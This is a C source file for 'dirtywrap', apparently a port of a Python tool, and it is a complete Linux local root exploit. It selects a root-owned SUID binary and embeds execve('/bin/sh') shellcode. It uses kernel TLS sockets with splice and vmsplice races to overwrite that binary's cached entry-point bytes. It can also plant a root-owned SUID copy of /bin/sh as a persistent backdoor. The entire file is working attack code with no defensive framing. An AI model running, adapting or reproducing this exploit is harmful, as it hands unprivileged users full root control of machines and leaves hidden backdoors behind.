/* dirtywrap.c - C port of dirtywrap.py (same CLI)
 * build: gcc dirtywrap.c -o dirtywrap
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <ctype.h>
#include <limits.h>
#include <dirent.h>
#include <signal.h>
#include <sched.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <sys/wait.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/uio.h>
#include <netinet/in.h>
#include <arpa/inet.h>

#ifndef SOL_TCP
#define SOL_TCP 6
#endif
#ifndef TCP_ULP
#define TCP_ULP 31
#endif
#ifndef SOL_TLS
#define SOL_TLS 282
#endif
#ifndef TLS_TX
#define TLS_TX 1
#endif
#ifndef MSG_MORE
#define MSG_MORE 0x8000
#endif
#ifndef MSG_DONTWAIT
#define MSG_DONTWAIT 0x40
#endif
#ifndef SPLICE_F_MORE
#define SPLICE_F_MORE 4
#endif

static const char *USAGE = "usage: dirtywrap [TARGET] [--suid <path>]\n";

static const unsigned char TLS_CRYPTO_INFO[40] = { 0x03, 0x03, 0x33 };

static const unsigned char PAYLOAD[] = {
    0x31, 0xff, 0x6a, 0x69, 0x58, 0x0f, 0x05, 0x31, 0xd2, 0x52,
    0x48, 0xb8, 0x2f, 0x62, 0x69, 0x6e, 0x2f, 0x73, 0x68, 0x00,
    0x50, 0x48, 0x89, 0xe7, 0x52, 0x57, 0x48, 0x89, 0xe6, 0x6a,
    0x3b, 0x58, 0x0f, 0x05
};
#define PAYLOAD_LEN ((int)sizeof(PAYLOAD))

static const char *CANDIDATES[] = {
    "/bin/su", "/usr/bin/su",
    "/usr/bin/chage", "/usr/bin/pkexec", "/usr/bin/passwd",
    "/usr/bin/crontab", "/usr/bin/mount", "/usr/bin/umount",
    "/usr/bin/fusermount", "/usr/bin/fusermount3", "/usr/bin/quota",
    "/usr/bin/newgrp", "/usr/bin/gpasswd", "/usr/bin/chfn",
    "/usr/bin/sudo", "/usr/sbin/exim", "/usr/sbin/userhelper",
    "/usr/bin/mount.nfs", "/usr/sbin/pam_timestamp_check"
};

static const char *SCAN_DIRS[] = {
    "/usr/bin", "/bin", "/usr/sbin", "/sbin", "/usr/local/bin", "/usr/local/sbin"
};

static const char *IPCMDS[] = {
    "unshare -Urn /sbin/ip l a x type bond 2>/dev/null",
    "unshare -Urn /usr/sbin/ip l a x type bond 2>/dev/null",
    "unshare -Urn ip l a x type bond 2>/dev/null"
};

static const char *TARGET = NULL;
static const char *g_target_arg = NULL;
static const char *g_suid = NULL;
static int g_sock = -1;
static pid_t g_child = -1;

/* ---- shlex.quote equivalent ---- */
static int q_unsafe(unsigned char c)
{
    return !(isalnum(c) || c == '_' || c == '@' || c == '%' || c == '+' ||
             c == '=' || c == ',' || c == ':' || c == '.' || c == '/' || c == '-');
}

static char *shq(const char *s)
{
    size_t n = strlen(s);
    if (n == 0) {
        char *r = malloc(3);
        if (!r) abort();
        memcpy(r, "''", 3);
        return r;
    }
    int need = 0;
    for (size_t i = 0; i < n; i++)
        if (q_unsafe((unsigned char)s[i])) { need = 1; break; }
    if (!need) {
        char *r = malloc(n + 1);
        if (!r) abort();
        memcpy(r, s, n + 1);
        return r;
    }
    size_t extra = 0;
    for (size_t i = 0; i < n; i++)
        if (s[i] == '\'') extra += 4;
    char *r = malloc(n + extra + 3);
    if (!r) abort();
    char *o = r;
    *o++ = '\'';
    for (size_t i = 0; i < n; i++) {
        if (s[i] == '\'') { memcpy(o, "'\"'\"'", 5); o += 5; }
        else *o++ = s[i];
    }
    *o++ = '\'';
    *o = '\0';
    return r;
}

/* ---- target detection ---- */
static int elf_ok(const char *path)
{
    int fd = open(path, O_RDONLY);
    if (fd < 0) return 0;
    unsigned char m[4];
    ssize_t r = read(fd, m, 4);
    close(fd);
    return r == 4 && m[0] == 0x7f && m[1] == 'E' && m[2] == 'L' && m[3] == 'F';
}

static int usable(const char *path)
{
    if (!path || !*path) return 0;
    struct stat st;
    if (stat(path, &st) != 0) return 0;
    if (!(st.st_mode & S_ISUID)) return 0;
    if (st.st_uid != 0) return 0;
    if (access(path, X_OK) != 0) return 0;
    return elf_ok(path);
}

static int cmp_str(const void *a, const void *b)
{
    return strcmp(*(const char *const *)a, *(const char *const *)b);
}

static const char *detect(char *out, size_t outsz)
{
    for (size_t i = 0; i < sizeof(CANDIDATES) / sizeof(CANDIDATES[0]); i++) {
        if (usable(CANDIDATES[i]))
            return CANDIDATES[i];
    }
    for (size_t i = 0; i < sizeof(SCAN_DIRS) / sizeof(SCAN_DIRS[0]); i++) {
        DIR *d = opendir(SCAN_DIRS[i]);
        if (!d) continue;
        char *names[16384];
        int cnt = 0;
        struct dirent *e;
        while ((e = readdir(d)) != NULL && cnt < 16384) {
            names[cnt] = strdup(e->d_name);
            if (names[cnt]) cnt++;
        }
        closedir(d);
        qsort(names, cnt, sizeof(names[0]), cmp_str);
        for (int j = 0; j < cnt; j++) {
            snprintf(out, outsz, "%s/%s", SCAN_DIRS[i], names[j]);
            int ok = usable(out);
            free(names[j]);
            if (ok) {
                for (int k = j + 1; k < cnt; k++) free(names[k]);
                return out;
            }
        }
        for (int j = 0; j < cnt; j++) free(names[j]);
    }
    return NULL;
}

/* ---- args ---- */
static void parse_args(int argc, char **argv)
{
    for (int i = 1; i < argc; i++) {
        const char *a = argv[i];
        if (!strcmp(a, "--suid")) {
            if (i + 1 >= argc) {
                fprintf(stderr, "SUID_MISSING: --suid needs a path\n");
                exit(2);
            }
            g_suid = argv[++i];
        } else if (!strncmp(a, "--suid=", 7)) {
            g_suid = a + 7;
        } else if (!strcmp(a, "-h") || !strcmp(a, "--help")) {
            fputs(USAGE, stderr);
            exit(0);
        } else {
            g_target_arg = a;
        }
    }
}

static const char *resolve(const char *arg, char *dbuf, size_t dblen)
{
    if (arg) {
        if (!usable(arg))
            fprintf(stderr, "TARGET_WARN %s (suid/root/elf/exec not satisfied), using anyway\n", arg);
        return arg;
    }
    const char *t = detect(dbuf, dblen);
    if (!t) {
        fprintf(stderr, "TARGET_NONE: no executable SUID root binary found\n");
        exit(2);
    }
    return t;
}

/* ---- root helper script ---- */
static char *suid_script(const char *path)
{
    char *q = shq(path);
    char dirbuf[PATH_MAX];
    const char *slash = strrchr(path, '/');
    if (!slash) {
        snprintf(dirbuf, sizeof(dirbuf), ".");
    } else if (slash == path) {
        snprintf(dirbuf, sizeof(dirbuf), "/");
    } else {
        size_t n = (size_t)(slash - path);
        if (n >= sizeof(dirbuf)) n = sizeof(dirbuf) - 1;
        memcpy(dirbuf, path, n);
        dirbuf[n] = '\0';
    }
    char *d = shq(dirbuf);
    char buf[8192];
    snprintf(buf, sizeof(buf),
             "F=$(awk '$2==\"/tmp\"{print $1}' /etc/fstab); "
             "[ -n \"$F\" ] && mount -o remount,exec,suid \"$F\" /tmp 2>/dev/null || mount -o remount,exec,suid /tmp 2>/dev/null || true; "
             "mkdir -p %s; rm -f %s; cp /bin/sh %s; chown root:root %s; chmod 4755 %s; ls -la %s; %s -p -c \"id -u\"; echo SUID_DONE; exit\n",
             d, q, q, q, q, q, q);
    free(q);
    free(d);
    return strdup(buf);
}

static int run_as_root(const char *script)
{
    int fds[2];
    if (pipe(fds) != 0) return -1;
    size_t len = strlen(script);
    ssize_t w = write(fds[1], script, len);
    (void)w;
    close(fds[1]);
    pid_t pid = fork();
    if (pid == 0) {
        dup2(fds[0], 0);
        close(fds[0]);
        execl(TARGET, TARGET, (char *)NULL);
        _exit(127);
    }
    close(fds[0]);
    int st = 0;
    if (pid > 0) waitpid(pid, &st, 0);
    return st;
}

static void verify_suid(const char *path)
{
    struct stat st;
    if (stat(path, &st) != 0) {
        fprintf(stderr, "SUID_FAIL stat=%s\n", strerror(errno));
        return;
    }
    unsigned mode = (unsigned)(st.st_mode & 07777);
    if (!(st.st_mode & S_ISUID) || st.st_uid != 0) {
        fprintf(stderr, "SUID_FAIL mode=%o uid=%d\n", mode, (int)st.st_uid);
        return;
    }
    char *q = shq(path);
    char cmd[PATH_MAX + 64];
    snprintf(cmd, sizeof(cmd), "%s -p -c 'id -u' 2>&1", q);
    free(q);
    char out[512];
    out[0] = '\0';
    FILE *f = popen(cmd, "r");
    if (f) {
        size_t used = 0;
        while (used < sizeof(out) - 1) {
            size_t r = fread(out + used, 1, sizeof(out) - 1 - used, f);
            if (r == 0) break;
            used += r;
        }
        out[used] = '\0';
        pclose(f);
    }
    size_t L = strlen(out);
    while (L && isspace((unsigned char)out[L - 1])) out[--L] = '\0';
    size_t i = 0;
    while (out[i] && isspace((unsigned char)out[i])) i++;
    if (i) memmove(out, out + i, L - i + 1);
    fprintf(stderr, "SUID_OK mode=%o uid=%d size=%ld id_u=%s\n",
            mode, (int)st.st_uid, (long)st.st_size, out[0] ? out : "?");
}

/* ---- race helper (fork + shared memory; dies with parent) ---- */
struct rstate {
    int step;
    int plen;
    char payload[4096];
};

static void stop_helper(void)
{
    if (g_child > 0) {
        kill(g_child, SIGKILL);
        waitpid(g_child, NULL, 0);
        g_child = -1;
    }
}

static inline void spin_until(struct rstate *st, int want)
{
    while (__atomic_load_n(&st->step, __ATOMIC_SEQ_CST) != want) {
#if defined(__x86_64__) || defined(__i386__)
        __asm__ volatile("pause");
#endif
    }
}

static int first_wrong_byte(int fd, uint64_t off)
{
    unsigned char cur[sizeof(PAYLOAD)];
    ssize_t r = pread(fd, cur, PAYLOAD_LEN, (off_t)off);
    if (r < 0) return -1;
    for (int i = 0; i < PAYLOAD_LEN; i++) {
        if (i >= r || cur[i] != PAYLOAD[i]) return i;
    }
    return -1;
}

int main(int argc, char **argv)
{
    setvbuf(stderr, NULL, _IONBF, 0);

    parse_args(argc, argv);

    char dbuf[PATH_MAX];
    TARGET = resolve(g_target_arg, dbuf, sizeof(dbuf));

    fprintf(stderr, "TARGET=%s\n", TARGET);
    fprintf(stderr, "MODE=%s\n", g_target_arg ? "EXPLICIT" : "AUTO-DETECT");
    if (g_suid && g_suid[0])
        fprintf(stderr, "SUID=%s\n", g_suid);
    fprintf(stderr, "PY=C\n");

    int tfd = open(TARGET, O_RDONLY);
    if (tfd < 0) {
        perror("open TARGET");
        return 1;
    }
    unsigned char eb[8];
    if (pread(tfd, eb, 8, 24) != 8) {
        fprintf(stderr, "ELF_READ_FAIL\n");
        return 1;
    }
    uint64_t entry_off = 0;
    for (int i = 7; i >= 0; i--)
        entry_off = (entry_off << 8) | eb[i];
    fprintf(stderr, "entry_off=%llu\n", (unsigned long long)entry_off);

    int sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock < 0) {
        perror("socket");
        return 1;
    }
    struct sockaddr_in sa;
    memset(&sa, 0, sizeof(sa));
    sa.sin_family = AF_INET;
    sa.sin_addr.s_addr = htonl(INADDR_ANY);
    if (bind(sock, (struct sockaddr *)&sa, sizeof(sa)) != 0) {
        perror("bind");
        return 1;
    }
    socklen_t sl = sizeof(sa);
    if (getsockname(sock, (struct sockaddr *)&sa, &sl) != 0) {
        perror("getsockname");
        return 1;
    }
    if (connect(sock, (struct sockaddr *)&sa, sizeof(sa)) != 0) {
        perror("connect");
        return 1;
    }

    for (size_t i = 0; i < sizeof(IPCMDS) / sizeof(IPCMDS[0]); i++) {
        if (system(IPCMDS[i]) == 0)
            break;
    }

    if (setsockopt(sock, SOL_TCP, TCP_ULP, "tls", 3) != 0 ||
        setsockopt(sock, SOL_TLS, TLS_TX, TLS_CRYPTO_INFO, sizeof(TLS_CRYPTO_INFO)) != 0) {
        fprintf(stderr, "KTLS_FAIL errno=%d\n", errno);
        return 3;
    }
    fprintf(stderr, "KTLS_OK\n");

    int pipefd[2];
    if (pipe(pipefd) != 0) {
        perror("pipe");
        return 1;
    }
    int sp[2];
    if (socketpair(AF_UNIX, SOCK_STREAM, 0, sp) != 0) {
        perror("socketpair");
        return 1;
    }

    static char gadget_buf[4096];

    struct rstate *st = mmap(NULL, sizeof(*st), PROT_READ | PROT_WRITE,
                             MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    if (st == MAP_FAILED) {
        perror("mmap");
        return 1;
    }
    st->step = 0;
    st->plen = 1;
    st->payload[0] = (char)0x90;

    g_sock = sock;
    g_child = fork();
    if (g_child < 0) {
        perror("fork");
        return 1;
    }
    if (g_child == 0) {
        prctl(PR_SET_PDEATHSIG, SIGKILL);
        if (getppid() == 1) _exit(0);
        for (;;) {
            int s = __atomic_load_n(&st->step, __ATOMIC_SEQ_CST);
            if (s == 1) {
                send(g_sock, st->payload, 1, MSG_MORE);
                __atomic_store_n(&st->step, 2, __ATOMIC_SEQ_CST);
            } else if (s == 3) {
                send(g_sock, st->payload, (size_t)st->plen, MSG_MORE);
                __atomic_store_n(&st->step, 4, __ATOMIC_SEQ_CST);
            }
        }
    }

    int deterministic = 1;
    int pos = first_wrong_byte(tfd, entry_off);
    int passes = 0;
    while (pos >= 0) {
        passes++;
        if (passes % 20 == 0)
            fprintf(stderr, "pass=%d pos=%d route=%s\n", passes, pos,
                    deterministic ? "det" : "race");
        int n = PAYLOAD_LEN - pos;
        int room = (int)(4096ULL - (entry_off + (uint64_t)pos) % 4096ULL);
        if (n > room) n = room;
        if (deterministic) {
            lseek(tfd, (off_t)(entry_off + (uint64_t)pos), SEEK_SET);
            splice(tfd, NULL, pipefd[1], NULL, (size_t)n, 0);
            splice(pipefd[0], NULL, sock, NULL, (size_t)n, SPLICE_F_MORE);
            send(sp[0], "CCCCCCCCCCCCCCCC", 16, 0);
            splice(sp[1], NULL, pipefd[1], NULL, 16, 0);
            splice(pipefd[0], NULL, sock, NULL, 16, SPLICE_F_MORE);
            send(sock, (const char *)PAYLOAD + pos, (size_t)n, MSG_MORE);
        } else {
            if (n > 15) n = 15;
            int filler = 16 - n;
            st->payload[0] = (char)0x90;
            memcpy(st->payload + 1, PAYLOAD + pos, (size_t)n);
            st->plen = 1 + n;
            __atomic_store_n(&st->step, 1, __ATOMIC_SEQ_CST);
            spin_until(st, 2);
            char cc[16];
            memset(cc, 'C', (size_t)filler);
            send(sp[0], cc, (size_t)filler, 0);
            lseek(tfd, (off_t)(entry_off + (uint64_t)pos), SEEK_SET);
            splice(tfd, NULL, pipefd[1], NULL, (size_t)n, 0);
            splice(sp[1], NULL, pipefd[1], NULL, (size_t)filler, 0);
            struct iovec iov;
            iov.iov_base = gadget_buf;
            iov.iov_len = 1;
            vmsplice(pipefd[1], &iov, 1, 0);
            __atomic_store_n(&st->step, 3, __ATOMIC_SEQ_CST);
            splice(pipefd[0], NULL, sock, NULL, (size_t)(n + filler + 1), 0);
            spin_until(st, 4);
            __atomic_store_n(&st->step, 0, __ATOMIC_SEQ_CST);
        }
        send(sock, "Z", 1, 0);
        {
            char *rbuf = malloc(1 << 20);
            if (rbuf) {
                recv(sock, rbuf, 1 << 20, MSG_DONTWAIT);
                free(rbuf);
            }
        }
        int nxt = first_wrong_byte(tfd, entry_off);
        if (deterministic && nxt == pos)
            deterministic = 0;
        pos = nxt;
    }

    fprintf(stderr, "OVERWRITE_DONE passes=%d\n", passes);

    if (g_suid && g_suid[0]) {
        char *script = suid_script(g_suid);
        int rst = run_as_root(script);
        free(script);
        fprintf(stderr, "ROOT_EXEC status=%d\n", rst);
        verify_suid(g_suid);
        stop_helper();
        return 0;
    }

    stop_helper();
    execl(TARGET, TARGET, (char *)NULL);
    perror("execl");
    return 1;
}
